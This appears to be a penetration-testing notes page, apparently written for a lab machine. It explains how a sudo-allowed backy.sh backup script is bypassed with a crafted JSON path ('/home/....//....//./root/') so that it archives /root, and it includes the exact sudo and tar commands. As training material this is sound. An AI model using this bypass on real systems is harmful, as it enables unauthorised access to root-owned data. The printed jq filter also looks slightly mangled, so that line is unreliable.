---
title: "Sudo backy.sh Script Abuse | Linux Privilege Escalation"
description: >-
  Sudo - backy.sh (script) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo backy.sh

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo - backy.sh (script)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples

We learn that `martin` can run `/usr/bin/backy.sh` as root.

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (538).png" alt=""><figcaption></figcaption></figure>

**The script checks:**

* That the given JSON file exists,
* That each path in `directories_to_archive` is under `/var/` or `/home/`,
* Removes `../` sequences via `jq`.

```bash
#!/bin/bash

if [[ $# -ne 1 ]]; then
    /usr/bin/echo "Usage: $0 <task.json>"
    exit 1
fi

json_file="$1"

if [[ ! -f "$json_file" ]]; then
    /usr/bin/echo "Error: File '$json_file' not found."
    exit 1
fi

allowed_paths=("/var/" "/home/")

updated_json=$(/usr/bin/jq '.directories_to_archive |= map(gsub("//.//./"; ""))' "$json_file")

/usr/bin/echo "$updated_json" > "$json_file"

directories_to_archive=$(/usr/bin/echo "$updated_json" | /usr/bin/jq -r '.directories_to_archive[]')

is_allowed_path() {
    local path="$1"
    for allowed_path in "${allowed_paths[@]}"; do
        if [[ "$path" == $allowed_path* ]]; then
            return 0
        fi
    done
    return 1
}

for dir in $directories_to_archive; do
    if ! is_allowed_path "$dir"; then
        /usr/bin/echo "Error: $dir is not allowed. Only directories under /var/ and /home/ are allowed."
        exit 1
    fi
done

/usr/bin/backy "$json_file"
```

**Bypass:**

A `pwned.json` file is configured:

```json
{
  "directories_to_archive": [
    "/home/....//....//./root/"
  ],
  "destination": "/home/martin/pwned"
}
```

Implementation:

```bash
sudo /usr/bin/backy.sh pwned.json
```

<figure><img src="../../.gitbook/assets/image (541).png" alt=""><figcaption></figcaption></figure>

Decompression:

```bash
tar -xf code_home_.._.._._root_2025_April.tar.bz2
```
